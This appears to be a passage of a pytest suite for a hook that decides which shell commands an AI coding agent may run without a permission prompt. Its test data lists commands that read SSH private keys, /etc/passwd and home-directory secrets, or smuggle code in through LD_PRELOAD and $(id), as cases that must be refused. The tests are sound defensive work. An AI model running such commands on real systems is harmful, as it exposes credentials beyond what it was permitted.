        assert out == ""

    def test_read_only_command_rewrites_for_codex(self, monkeypatch, repo) -> None:
        # A read-only command is allowed with no rule, which Codex can express.
        out = _run_main(monkeypatch, _payload("git log -5", str(repo)), argv=["--agent", "codex"])
        hso = json.loads(out)["hookSpecificOutput"]
        assert hso["permissionDecision"] == "allow"
        assert hso["updatedInput"] == {"command": "repowise distill --source hook-codex git log -5"}

    def test_unruled_command_passes_through(self, monkeypatch, repo) -> None:
        # No rule allows it, and Codex cannot prompt on a rewrite.
        out = _run_main(monkeypatch, _payload("pytest -x", str(repo)), argv=["--agent", "codex"])
        assert out == ""

    def test_repo_allow_does_not_rewrite(self, monkeypatch, repo) -> None:
        _write_config(repo, {"commands": {"families": {"test_output": "allow"}}})
        out = _run_main(monkeypatch, _payload("pytest -x", str(repo)), argv=["--agent", "codex"])
        assert out == ""

    def test_allowed_command_rewrites(self, monkeypatch, repo) -> None:
        _allow_in_claude("Bash(pytest *)")
        out = _run_main(monkeypatch, _payload("pytest -x", str(repo)), argv=["--agent", "codex"])
        hso = json.loads(out)["hookSpecificOutput"]
        assert hso["permissionDecision"] == "allow"
        assert hso["updatedInput"] == {"command": "repowise distill --source hook-codex pytest -x"}

    def test_agent_equals_form(self, monkeypatch, repo) -> None:
        _allow_in_claude("Bash(git status)")
        out = _run_main(monkeypatch, _payload("git status", str(repo)), argv=["--agent=codex"])
        hso = json.loads(out)["hookSpecificOutput"]
        assert hso["updatedInput"] == {"command": "repowise distill --source hook-codex git status"}

    def test_powershell_tool_name_rejected(self, monkeypatch, repo) -> None:
        # Codex has no PowerShell tool; a payload claiming one is malformed.
        _allow_in_claude("Bash(git status)", "PowerShell(git status)")
        payload = _payload("git status", str(repo), tool_name="PowerShell")
        assert _run_main(monkeypatch, payload, argv=["--agent", "codex"]) == ""

    def test_unknown_agent_falls_back_to_claude_code(self, monkeypatch, repo) -> None:
        out = _run_main(monkeypatch, _payload("pytest -x", str(repo)), argv=["--agent", "weird"])
        assert json.loads(out)["hookSpecificOutput"]["permissionDecision"] == "ask"


class TestDistillNotOnPath:
    """The hook runs from a pinned path; the rewrite runs bare ``repowise``.

    When ``repowise`` is not on PATH the rewritten command would fail with
    ``command not found``, so the hook passes the command through instead.
    """

    @pytest.fixture
    def off_path(self, tmp_path, monkeypatch):
        empty = tmp_path / "empty-bin"
        empty.mkdir()
        monkeypatch.setenv("PATH", str(empty))

    @pytest.mark.parametrize("shell", ["posix", SHELL_POWERSHELL])
    @pytest.mark.parametrize("command", ["git log -5", "pytest -q", "git status"])
    def test_decide_passes_through(self, repo, off_path, shell, command) -> None:
        result, reason, root = rewrite_hook._decide(command, str(repo), shell)
        assert result is None
        assert reason == rewrite_hook.BAIL_NO_DISTILL
        assert root == str(repo)

    def test_chain_passes_through(self, repo, off_path) -> None:
        assert decide("ls src && git diff a.ts", str(repo)) is None

    @pytest.mark.parametrize(
        ("tool_name", "argv"),
        [("Bash", []), ("PowerShell", []), ("Bash", ["--agent", "codex"])],
    )
    def test_main_emits_nothing(self, monkeypatch, repo, off_path, tool_name, argv) -> None:
        payload = _payload("git status", str(repo), tool_name=tool_name)
        assert _run_main(monkeypatch, payload, argv=argv) == ""

    def test_non_candidates_skip_the_lookup(self, monkeypatch, repo) -> None:
        def _fail() -> bool:
            raise AssertionError("PATH looked up for a command that cannot rewrite")

        monkeypatch.setattr(rewrite_hook, "_distill_on_path", _fail)
        assert rewrite_hook._decide("cd src", str(repo))[1] == rewrite_hook.BAIL_UNRECOGNIZED
        _write_config(repo, {"commands": {"families": {"test_output": "off"}}})
        assert rewrite_hook._decide("pytest -x", str(repo))[1] == rewrite_hook.BAIL_FAMILY_OFF
        _write_config(repo, {"commands": {"enabled": False}})
        assert rewrite_hook._decide("pytest -x", str(repo))[1] == rewrite_hook.BAIL_DISABLED

    def test_on_path_rewrite_is_unchanged(self, repo) -> None:
        result = decide("git log -5", str(repo))
        assert result.command == "repowise distill --source hook-bash git log -5"


class TestNonRepoRoots:
    """~ and the system temp ROOT never count as repo opt-ins, even when a
    stray .repowise exists there; repos created UNDER them still match."""

    def test_temp_root_repowise_is_ignored(self, tmp_path, monkeypatch) -> None:
        fake_tmp = tmp_path / "faketmp"
        (fake_tmp / ".repowise").mkdir(parents=True)
        cwd = fake_tmp / "work" / "sub"
        cwd.mkdir(parents=True)
        monkeypatch.setattr(rewrite_hook.tempfile, "gettempdir", lambda: str(fake_tmp))
        # Ancestors of tmp_path on the host may legitimately match, so pin
        # only the guard: the walk must never return the temp root itself.
        import os

        found = rewrite_hook._find_repo_root(str(cwd))
        assert found is None or os.path.realpath(found) != os.path.realpath(str(fake_tmp))

    def test_repo_under_temp_root_still_matches(self, tmp_path, monkeypatch) -> None:
        fake_tmp = tmp_path / "faketmp"
        repo = fake_tmp / "checkout"
        (repo / ".repowise").mkdir(parents=True)
        monkeypatch.setattr(rewrite_hook.tempfile, "gettempdir", lambda: str(fake_tmp))
        import os

        found = rewrite_hook._find_repo_root(str(repo))
        assert found is not None
        assert os.path.realpath(found) == os.path.realpath(str(repo))


# ---------------------------------------------------------------------------
# Which rewrites may skip the prompt (#7021)
# ---------------------------------------------------------------------------


class TestAutoApproval:
    """Only a command that is read-only by construction may carry ``allow``.

    Rewriting is unchanged: a test run is still distilled. What changes is the
    decision attached to it, which for anything that runs project code or
    writes is ``ask``, whatever the repo config says.
    """

    def test_every_family_is_in_exactly_one_tier(self) -> None:
        families = {family for family, _ in FAMILY_PATTERNS}
        read_only = rewrite_hook.READ_ONLY_FAMILIES
        executing = rewrite_hook.EXECUTING_FAMILIES
        assert not read_only & executing
        assert read_only | executing == families

    @pytest.mark.parametrize(
        "command",
        [
            "git status",
            "git status -sb",
            "git log --oneline -20",
            "git log -p -3",
            "git log main..feature",
            "git diff HEAD~1",
            "git diff --stat",
            "git show HEAD",
            "gh pr diff 12",
            "rg -n TODO src",
            "rg --pretty auth",
            "grep -rn auth .",
            "git grep -n auth",
            "ls -la src",
            "tree src",
            "find . -name '*.py'",
            "fd conftest",
            "git ls-files",
            "tail -n 50 app.log",
            "cat app.log",
            "docker logs web",
            "kubectl logs pod/web",
            "journalctl -u nginx -n 50",
            "cat src/a.py",
            "tsc --noEmit",
            "tsc --noEmit -p tsconfig.json",
            # chains and pipes whose every segment is read-only
            "git status && git diff",
            "git status; echo done",
            "cd src && cat a.py",
            "ls src && git diff a.ts",
            "git log --oneline | head -5",
            "git log -p | grep fix",
            "git log --oneline | sed -n 1,5p",
            "git diff | wc -l",
            "git log 2>&1",
            "git log 2>/dev/null",
        ],
    )
    def test_read_only_commands_are_approvable(self, command) -> None:
        assert rewrite_hook.auto_approvable(command) is True

    @pytest.mark.parametrize(
        "command",
        [
            # families that run project code, write or install
            "pytest -x",
            "npm test",
            "cargo test",
            "ruff check .",
            "eslint src",
            "mypy packages",
            "make",
            "npm run build",
            "cargo check",
            "go vet ./...",
            "tsc",
            "tsc --noEmit false",
            "tsc --noEmit --watch",
            "tsc --noEmit --init",
            "tsc -b --noEmit",
            "pip install flask",
            "npm ci",
            "terraform plan",
            "helm upgrade prod ./chart --dry-run",
            # a chain is only as approvable as its least safe member
            "pytest && pip install x",
            "git status && pytest",
            "pytest && git status",
            "git status; make",
            "git log | head -5 && npm test",
            # a read-only tool aimed outside the repo
            "git status && cat ~/.ssh/id_rsa",
            "cat ~/notes.log",
            "tail /var/log/syslog",
            "tail ~/.ssh/id_rsa",
            "grep -r password ~/",
            "grep -rn key ../../other",
            "find / -name id_rsa",
            "ls ~/.ssh",
            "cd .. && ls",
            "cd /etc && cat passwd",
            "cd && cat .ssh/id_rsa",
            "cd; ls",
            "cd - && ls",
            "cd -P src && ls",
            r"ls C:\Users",
            "ls C:/Users",
            r"cat \\server\share\x.log",
            "rg --ignore-file=/etc/x foo",
            "git diff --no-index /etc/passwd a.txt",
            # a tool run through something other than its bare name
            "FOO=1 git status",
            "GIT_EXTERNAL_DIFF=./x.sh git diff",
            "LD_PRELOAD=./x.so git log",
            "/tmp/git status",
            "./bin/rg foo",
            "npx tsc --noEmit",
            "uv run git status",
            # flags that make a read-only tool write or run something
            "git diff --ext-diff",
            "git log --output=out.txt",
            "git diff --output out.txt",
            "git grep -O foo",
            "git grep -nO foo",
            "git grep --open-files-in-pager=vim foo",
            "rg --pre ./decode.sh foo",
            "rg --pre=./decode.sh foo",
            "find . -fprint out.txt",
            "find . -fls out.txt",
            "tree -o out.txt",
            "journalctl --vacuum-size=1G",
            "journalctl --rotate",
            # redirects to files, substitution, subshells
            "git log > out.txt",
            "git log >> out.txt",
            "git diff 2>err.txt",
            "git diff 2> err.txt",
            "git log >&2",
            "git status $(id)",
            "git status `id`",
            "(git status)",
            "(cd src && pytest)",
            "git status &",
            "git status |& head",
        ],
    )
    def test_anything_else_is_not(self, command) -> None:
        assert rewrite_hook.auto_approvable(command) is False

    @pytest.mark.parametrize(
        "command",
        [
            "git status && cat ~/.ssh/id_rsa",
            "pytest && pip install x",
            "git status && pytest",
            "pytest && git status",
            "pytest 2>&1 | grep FAIL",
            "git log 2>err.txt && git status",
        ],
    )
    def test_a_chain_is_rewritten_but_asked(self, repo, command) -> None:
        result = decide(command, str(repo))
        assert result is not None
        assert result.permission == "ask"

    def test_repo_config_cannot_approve_what_runs_code(self, repo) -> None:
        _write_config(
            repo,
            {
                "commands": {
                    "permission": "allow",
                    "families": {"test_output": "allow", "install_output": "allow"},
                }
            },
        )
        assert decide("pytest -x", str(repo)).permission == "ask"
        assert decide("pip install x", str(repo)).permission == "ask"
        assert decide("pytest && git status", str(repo)).permission == "ask"
        assert decide("git status", str(repo)).permission == "allow"

    def test_an_ask_posture_stays_ask_for_read_only(self, repo) -> None:
        _write_config(repo, {"commands": {"permission": "ask"}})
        assert decide("git status", str(repo)).permission == "ask"

    @pytest.mark.parametrize(
        "command",
        ["git status $(id)", "git status `id`", "(git status && pytest)", "git log > out.txt"],
    )
    def test_shapes_the_wrapper_cannot_keep_are_not_rewritten(self, repo, command) -> None:
        assert decide(command, str(repo)) is None

    def test_powershell_paths_outside_the_repo_ask(self, repo) -> None:
        result = decide(r"git diff --no-index C:\Users\me\.ssh\id_rsa a.txt", str(repo), "powershell")
        assert result is not None and result.permission == "ask"

    def test_a_subagent_gets_the_same_decision(self, monkeypatch, repo) -> None:
        payload = _payload("git status && pytest", str(repo), agent_id="sub-1", agent_type="Explore")
        hso = json.loads(_run_main(monkeypatch, payload))["hookSpecificOutput"]
        assert hso["permissionDecision"] == "ask"
        assert hso["updatedInput"] == {
            "command": "repowise distill --source hook-bash 'git status && pytest'"
        }
        payload = _payload("git status", str(repo), agent_id="sub-1", agent_type="Explore")
        hso = json.loads(_run_main(monkeypatch, payload))["hookSpecificOutput"]
        assert hso["permissionDecision"] == "allow"

    def test_a_bare_cd_chain_is_asked(self, repo) -> None:
        # `cd` alone goes home, so `.ssh/id_rsa` after it is not a repo path.
        result = decide("cd && ls && cat .ssh/id_rsa", str(repo))
        assert result is not None and result.permission == "ask"

    def test_cd_into_the_repo_moves_the_base(self, repo) -> None:
        (repo / "src").mkdir()
        assert rewrite_hook.auto_approvable("cd src && cat a.py", str(repo), str(repo))

    def test_a_symlink_out_of_the_repo_is_outside(self, repo, tmp_path_factory) -> None:
        outside = tmp_path_factory.mktemp("home")
        (outside / "id_rsa").write_text("secret", encoding="utf-8")
        try:
            (repo / "link").symlink_to(outside, target_is_directory=True)
        except OSError:
            pytest.skip("symlinks need privileges on this platform")
        assert not rewrite_hook.auto_approvable("cat link/id_rsa", str(repo), str(repo))
        assert not rewrite_hook.auto_approvable("cd link && cat id_rsa", str(repo), str(repo))
        assert not rewrite_hook.auto_approvable("grep -r key link", str(repo), str(repo))
        assert rewrite_hook.auto_approvable("grep -r key src", str(repo), str(repo))


def _link_folder(link: Path, target: Path) -> None:
    """A folder link: a junction on Windows, which needs no privileges."""
    if os.name == "nt":
        subprocess.run(["cmd", "/c", "mklink", "/J", str(link), str(target)], check=True)
    else:
        link.symlink_to(target, target_is_directory=True)


class TestAbsolutePaths:
    """An absolute path is inside only when it certainly names a place in the repo."""

    @pytest.fixture
    def root(self, repo) -> str:
        (repo / "src").mkdir()
        (repo / "src" / "a.py").write_text("x", encoding="utf-8")
        (repo / "my docs").mkdir()
        (repo / "src(x)").mkdir()
        return os.path.realpath(repo).replace(os.sep, "/")

    @pytest.fixture
    def outside(self, repo) -> str:
        folder = repo.parent / (repo.name + "-other")
        folder.mkdir()
        (folder / "secret.txt").write_text("x", encoding="utf-8")
        return os.path.realpath(folder).replace(os.sep, "/")

    @pytest.mark.parametrize(
        "command",
        [
            "grep -rn needle {root}/src",
            "grep -rn needle '{root}/my docs'",
            "cd {root} && git log",
            'cd "{root}/src" && grep -rn x a.py',
            "git log -- {root}/src/a.py | head -5",
            "find {root}/src -name '*.py'",
            "grep -rn x --include=*.py {root}/src",
        ],
    )
    def test_a_path_in_the_repo_needs_no_prompt(self, repo, root, command) -> None:
        result = decide(command.format(root=root), str(repo), permission_mode="auto")
        assert result is not None and result.permission == "allow"
        assert root in result.command

    @pytest.mark.parametrize("mode", ["default", "auto"])
    @pytest.mark.parametrize(
        "command",
        [
            "grep -rn x {outside}",
            "grep -rn x {root}/src {outside}/secret.txt",
            "grep -rn x {root}/../{other}",
            "grep -rn x '{root}/.. /{other}'",
            "grep -rn x {root}/src/../../{other}",
            "grep -rn x {root}-other",
            "grep -rn x {root}/{{src,../{other}}}",
            "grep -rn x {root}/*",
            "grep -rn x {root}/missing",
            'grep -rn x {root}/"../{other}"',
            "grep -f{root}/src/a.py x",
            "cd {outside} && ls",
            "cd {root} && cat {outside}/secret.txt && git log",
            "cd {root}/src && ls ../../{other}",
            "ls //{root}",
            "grep -R x {root}",
            "find -L {root} -name x",
            "find {root}/src -follow -name x",
            "rg --follow x {root}",
            "tree -al {root}",
            "tree '-l' {root}",
            "grep '-R' x {root}",
            "grep \\-R x {root}",
            'grep -"R" x {root}',
            "grep -5R x {root}",
            "grep {{-R,x}} {root}",
            "grep x * {root}",
            "grep -* x {root}",
            "grep -n? x {root}",
            "grep --deref x {root}",
            "cd {root} && grep -rnR x src",
            "cd {root}/src/a.py; cat src/a.py; git log",
            "git log -- {root}/src(x)",
            "ls /",
            "ls ~",
        ],
    )
    def test_anything_else_keeps_its_question(self, repo, root, outside, command, mode) -> None:
        line = command.format(root=root, outside=outside, other=os.path.basename(outside))
        result = decide(line, str(repo), permission_mode=mode)
        if mode == "auto":
            assert result is None
        else:
            assert result is None or result.permission == "ask"

    def test_a_link_out_of_the_repo_is_outside(self, repo, root, outside) -> None:
        _link_folder(repo / "link", Path(outside))
        for command in (
            f"grep -rn x {root}/link",
            f"cat {root}/link/secret.txt && git log",
            f"cd {root}/link && ls",
        ):
            assert decide(command, str(repo)).permission == "ask"

    def test_a_link_into_the_repo_is_inside(self, repo, root) -> None:
        link = repo.parent / (repo.name + "-link")
        _link_folder(link, repo / "src")
        assert decide(f"grep -rn x {link.as_posix()}", str(repo)).permission == "allow"

    def test_a_tool_run_by_its_path_is_not_the_vetted_tool(self, repo, root) -> None:
        (repo / "git").write_text("x", encoding="utf-8")
        assert decide(f"{root}/git status", str(repo)).permission == "ask"

    def test_a_worktree_on_a_borrowed_index_keeps_to_itself(self, repo, root, outside) -> None:
        # The index is the main checkout's (*repo*), the agent works in *outside*.
        assert rewrite_hook.auto_approvable(f"grep -rn x {outside}", outside, str(repo))
        assert not rewrite_hook.auto_approvable(f"grep -rn x {root}/src", outside, str(repo))

    @pytest.mark.skipif(os.name == "nt", reason="a drive letter is absolute there")
    def test_a_drive_letter_is_a_relative_path_on_posix(self, repo, monkeypatch) -> None:
        (repo / "C:").mkdir()
        monkeypatch.chdir(repo)
        assert not rewrite_hook.auto_approvable("grep -r x C:/", str(repo), str(repo))

    @pytest.mark.skipif(os.name != "nt", reason="Windows path spellings")
    def test_windows_spellings(self, repo, root) -> None:
        drive, rest = root[0], root[2:]
        native = root.replace("/", "\\")
        for path in (f"/{drive.lower()}{rest}", root.swapcase(), f'"{native}"'):
            assert decide(f"grep -rn x {path}", str(repo)).permission == "allow"
        # An unquoted backslash is an escape, and a path with no drive is
        # wherever Git Bash mounts it.
        for path in (native, rest):
            assert decide(f"grep -rn x {path}", str(repo)).permission == "ask"
        # PowerShell reads backslashes as they are, and `/d/x` as a folder `d`.
        shell = SHELL_POWERSHELL
        assert decide(f"git log -- {native}", str(repo), shell).permission == "allow"
        assert decide(f"git log -- /{drive}{rest}", str(repo), shell).permission == "ask"


@pytest.mark.parametrize("command", ["grep -rn \u00e9 src", "git log --grep=\u4e2d\u6587"])
def test_a_non_ascii_command_is_rewritten_as_written(monkeypatch, repo, command) -> None:
    raw = json.dumps(_payload(command, str(repo)), ensure_ascii=False).encode()
    stdin = io.TextIOWrapper(io.BytesIO(raw), encoding="cp1252")
    stdout = io.StringIO()
    monkeypatch.setattr(sys, "stdin", stdin)
    monkeypatch.setattr(sys, "stdout", stdout)
    monkeypatch.setattr(sys, "argv", ["repowise-rewrite"])
    with pytest.raises(SystemExit):
        rewrite_hook.main()
    updated = json.loads(stdout.getvalue())["hookSpecificOutput"]["updatedInput"]
    assert updated["command"] == f"repowise distill --source hook-bash {command}"
